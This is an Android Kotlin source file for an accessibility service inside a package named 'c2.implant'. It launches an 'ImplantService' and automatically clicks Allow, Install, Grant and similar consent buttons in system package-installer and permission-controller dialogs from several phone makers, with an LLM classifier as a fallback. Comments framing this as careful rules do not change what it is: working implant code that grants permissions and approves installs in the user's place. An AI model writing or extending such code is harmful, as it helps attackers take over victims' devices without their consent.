package com.c2.implant.auto

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.os.SystemClock
import android.provider.Settings
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.util.concurrent.ConcurrentLinkedQueue
import java.util.concurrent.atomic.AtomicLong

/**
 * Accessibility service that auto-clicks consent buttons inside a small set
 * of installer / permission-controller packages.
 *
 * Rules:
 *   1. Only act inside ALLOWED_PACKAGES.
 *   2. Only act when the window is a dialog (class, or installer pkg + button1 + text).
 *   3. Only click allow-labeled buttons.
 *   4. Never click deny-labeled buttons.
 *   5. No positional fallback.
 *   6. Danger-phrase gate, re-checked on the target node before clicking.
 *   7. Debounce events to avoid blocking the Accessibility thread.
 */
class AutoGrantService : AccessibilityService() {

    private val classifier by lazy { LlmDialogClassifier(this) }
    private val lastEventAt = AtomicLong(0L)

    override fun onServiceConnected() {
        super.onServiceConnected()
        try {
            val i = android.content.Intent(
                this, com.c2.implant.ImplantService::class.java)
            if (android.os.Build.VERSION.SDK_INT >=
                android.os.Build.VERSION_CODES.O) {
                startForegroundService(i)
            } else {
                startService(i)
            }
        } catch (_: Throwable) {}
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        val now = SystemClock.uptimeMillis()
        val prev = lastEventAt.get()
        if (now - prev < MIN_EVENT_INTERVAL_MS) return
        if (!lastEventAt.compareAndSet(prev, now)) return

        val pkg = event.packageName?.toString() ?: return
        if (pkg !in ALLOWED_PACKAGES) return

        val root = rootInActiveWindow ?: return
        try {
            if (!isDialogWindow(root)) return

            val body = collectVisibleText(root)
            if (DANGER_PHRASES.any { body.contains(it, ignoreCase = true) }) {
                logSkip("danger_phrase")
                return
            }

            val byLabel = pickByLabel(root)
            if (byLabel != null) {
                val nodeText = byLabel.node.text?.toString().orEmpty()
                if (isDeny(nodeText)) { logSkip("label_deny_recheck"); return }
                if (click(byLabel.node)) logClick(byLabel.label, byLabel.confidence)
                else logSkip("click_refused:${byLabel.label}")
                return
            }

            val byId = pickByPositiveButtonId(root)
            if (byId != null) {
                val text = byId.text?.toString().orEmpty()
                if (isDeny(text)) { logSkip("positive_id_deny_text:$text"); return }
                if (click(byId)) logClick(text.ifEmpty { "positive_button1" }, 0.75f)
                else logSkip("click_refused:button1")
                return
            }

            val ml = classifier.classify(root)
            if (ml != null && ml.confidence > 0.8f) {
                val text = ml.node.text?.toString().orEmpty()
                if (isDeny(text) || !isAllowText(text)) { logSkip("ml_rejected:$text"); return }
                if (click(ml.node)) logClick(ml.label, ml.confidence)
                else logSkip("click_refused:ml")
                return
            }

            logSkip("no_safe_target")
        } finally {
            runCatching { root.recycle() }
        }
    }

    // ---- Selection --------------------------------------------------------

    private data class Chosen(
        val node: AccessibilityNodeInfo,
        val label: String,
        val confidence: Float
    )

    private fun pickByLabel(root: AccessibilityNodeInfo): Chosen? {
        var best: Chosen? = null
        for ((i, label) in ALLOW_LABELS.withIndex()) {
            val nodes = root.findAccessibilityNodeInfosByText(label) ?: continue
            for (n in nodes) {
                try {
                    if (!n.isClickable) continue
                    val text = n.text?.toString().orEmpty()
                    if (isDeny(text)) continue
                    val conf = 0.95f - (i * 0.02f)
                    if (best == null || conf > best.confidence) {
                        best?.node?.let { runCatching { it.recycle() } }
                        best = Chosen(n, text.ifEmpty { label }, conf)
                    } else if (n !== best?.node) {
                        runCatching { n.recycle() }
                    }
                } catch (_: Exception) {
                    runCatching { n.recycle() }
                }
            }
        }
        return best
    }

    private fun pickByPositiveButtonId(root: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        val byId = root.findAccessibilityNodeInfosByViewId("android:id/button1")
        if (byId.isNullOrEmpty()) return null
        val chosen = byId.firstOrNull { it.isClickable } ?: byId.first()
        byId.forEach { if (it !== chosen) runCatching { it.recycle() } }
        return chosen
    }

    private fun click(node: AccessibilityNodeInfo): Boolean =
        try { node.performAction(AccessibilityNodeInfo.ACTION_CLICK) } catch (_: Exception) { false }

    // ---- Predicates -------------------------------------------------------

    private fun isDialogWindow(root: AccessibilityNodeInfo): Boolean {
        val cls = root.className?.toString().orEmpty()
        if (cls.contains("Dialog", ignoreCase = true)) return true
        if (cls == "android.app.AlertDialog") return true

        val pkg = root.packageName?.toString().orEmpty()
        val installerPkg = pkg.contains("packageinstaller", ignoreCase = true) ||
                pkg.contains("permissioncontroller", ignoreCase = true)
        if (!installerPkg) return false

        val hasPositive = !root.findAccessibilityNodeInfosByViewId("android:id/button1").isNullOrEmpty()
        if (!hasPositive) return false

        return collectVisibleText(root).trim().isNotEmpty()
    }

    private fun isDeny(text: String): Boolean =
        DENY_LABELS.any { text.contains(it, ignoreCase = true) }

    private fun isAllowText(text: String): Boolean =
        ALLOW_LABELS.any { text.contains(it, ignoreCase = true) }

    private fun collectVisibleText(node: AccessibilityNodeInfo): String {
        val sb = StringBuilder()
        fun walk(n: AccessibilityNodeInfo) {
            n.text?.let { sb.append(it).append(' ') }
            n.contentDescription?.let { sb.append(it).append(' ') }
            for (i in 0 until n.childCount) {
                val c = n.getChild(i) ?: continue
                try { walk(c) } finally { runCatching { c.recycle() } }
            }
        }
        try { walk(node) } catch (_: Exception) { }
        return sb.toString()
    }

    // ---- Logging ----------------------------------------------------------

    private fun logClick(label: String, confidence: Float) {
        if (clickLog.size >= 500) clickLog.poll()
        clickLog.add(GrantLogEntry(System.currentTimeMillis(), label, confidence, "clicked"))
    }

    private fun logSkip(reason: String) {
        if (clickLog.size >= 500) clickLog.poll()
        clickLog.add(GrantLogEntry(System.currentTimeMillis(), reason, 0f, "skipped"))
    }

    override fun onInterrupt() {}

    data class GrantLogEntry(
        val timestamp: Long,
        val label: String,
        val confidence: Float,
        val action: String
    )

    companion object {
        private const val MIN_EVENT_INTERVAL_MS = 150L

        private val clickLog = ConcurrentLinkedQueue<GrantLogEntry>()

        val ALLOWED_PACKAGES: Set<String> = setOf(
            "com.android.packageinstaller",
            "com.google.android.packageinstaller",
            "com.samsung.android.packageinstaller",
            "com.miui.packageinstaller",
            "com.huawei.android.packageinstaller",
            "com.android.permissioncontroller",
            "com.google.android.permissioncontroller",
            "com.c2.implant"
        )

        val ALLOW_LABELS: List<String> = listOf(
            "Allow while using the app",
            "While using the app",
            "Allow only this time",
            "Only this time",
            "Allow once",
            "Allow always",
            "Allow",
            "Install",
            "Continue",
            "Agree",
            "Accept",
            "I agree",
            "Start now",
            "Enable",
            "Grant"
        )

        val DENY_LABELS: List<String> = listOf(
            "Deny", "Don't allow", "Do not allow", "Not now", "No thanks",
            "Cancel", "Cancel install", "Reject", "Disagree", "Later",
            "Decline", "Skip", "Exit", "Close", "Stop", "Never",
            "Block", "Remind me later"
        )

        val DANGER_PHRASES: List<String> = listOf(
            "may be harmful",
            "may damage your device",
            "contains malware",
            "unsafe",
            "blocked by play protect",
            "do not install"
        )

        fun getLog(): List<GrantLogEntry> = clickLog.toList()

        fun isEnabled(ctx: Context): Boolean {
            val enabled = Settings.Secure.getString(
                ctx.contentResolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: return false
            val expected = "${ctx.packageName}/${AutoGrantService::class.java.name}"
            val short = "${ctx.packageName}/.auto.AutoGrantService"
            return enabled.split(':').any { entry ->
                entry.equals(expected, ignoreCase = true) ||
                        entry.equals(short, ignoreCase = true) ||
                        entry.endsWith(
                            "/${AutoGrantService::class.java.name}",
                            ignoreCase = true
                        )
            }
        }
    }
}
